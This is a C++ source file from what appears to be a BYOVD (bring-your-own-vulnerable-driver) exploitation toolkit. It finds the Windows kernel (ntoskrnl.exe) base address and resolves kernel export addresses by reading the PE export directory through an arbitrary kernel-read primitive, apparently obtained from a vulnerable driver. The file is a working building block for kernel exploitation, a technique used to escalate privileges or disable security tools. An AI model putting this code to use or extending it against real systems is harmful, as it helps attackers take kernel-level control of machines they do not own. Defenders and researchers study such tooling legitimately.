// nt.cpp — NT kernel symbol resolver (phnt-based).
// Locates ntoskrnl.exe in the loaded module list and resolves named exports
// by walking the kernel PE export directory via the arbitrary-read primitive.

#include "primitive.hpp"
#include <windows.h>
#include <winternl.h>
#include <vector>
#include <string>
#include <unordered_map>
#include <cstring>
#include <iostream>

// phnt is included as a header-only dependency; adjust path as needed.
// #include <phnt_windows.h>
// #include <phnt.h>

namespace byovd {
namespace nt {

// Locate ntoskrnl base via EnumDeviceDrivers / NtQuerySystemInformation.
uint64_t find_ntoskrnl_base() {
    // Try PSAPI approach (requires SeDebugPrivilege or high IL on some builds)
    HMODULE mods[1024];
    DWORD needed{};
    // EnumDeviceDrivers returns kernel-VA base addresses
    if (!EnumDeviceDrivers(reinterpret_cast<LPVOID*>(mods),
                           sizeof(mods), &needed)) {
        return 0;
    }
    // ntoskrnl is usually first; validate by reading the MZ header via primitive
    // (caller must do that — we just return the first candidate here)
    return reinterpret_cast<uint64_t>(mods[0]);
}

// Walk the export directory of a kernel module loaded at `kbase`
// and return a map of name → RVA.
std::unordered_map<std::string, uint32_t>
enumerate_exports(IPrimitive& prim, uint64_t kbase) {
    std::unordered_map<std::string, uint32_t> exports;

    // Read DOS header
    IMAGE_DOS_HEADER dos{};
    if (!prim.read_kernel(kbase, &dos, sizeof(dos))) return exports;
    if (dos.e_magic != IMAGE_DOS_SIGNATURE) return exports;

    // Read NT headers
    IMAGE_NT_HEADERS64 nt{};
    if (!prim.read_kernel(kbase + dos.e_lfanew, &nt, sizeof(nt))) return exports;

    auto& export_dir_entry =
        nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!export_dir_entry.VirtualAddress) return exports;

    IMAGE_EXPORT_DIRECTORY ed{};
    if (!prim.read_kernel(kbase + export_dir_entry.VirtualAddress, &ed, sizeof(ed)))
        return exports;

    // Read name RVA table
    std::vector<uint32_t> name_rvas(ed.NumberOfNames);
    std::vector<uint16_t> ordinals(ed.NumberOfNames);
    std::vector<uint32_t> func_rvas(ed.NumberOfFunctions);

    if (!prim.read_kernel(kbase + ed.AddressOfNames, name_rvas.data(),
                          ed.NumberOfNames * 4)) return exports;
    if (!prim.read_kernel(kbase + ed.AddressOfNameOrdinals, ordinals.data(),
                          ed.NumberOfNames * 2)) return exports;
    if (!prim.read_kernel(kbase + ed.AddressOfFunctions, func_rvas.data(),
                          ed.NumberOfFunctions * 4)) return exports;

    for (uint32_t i = 0; i < ed.NumberOfNames; ++i) {
        char name[256]{};
        prim.read_kernel(kbase + name_rvas[i], name, sizeof(name) - 1);
        exports[name] = func_rvas[ordinals[i]];
    }

    std::cout << "[nt] Resolved " << exports.size()
              << " exports from module at 0x" << std::hex << kbase << std::dec << "\n";
    return exports;
}

// Resolve a single export by name; returns kernel VA or 0.
uint64_t resolve(IPrimitive& prim, uint64_t kbase, const std::string& name) {
    auto map = enumerate_exports(prim, kbase);
    auto it = map.find(name);
    if (it == map.end()) return 0;
    return kbase + it->second;
}

} // namespace nt
} // namespace byovd
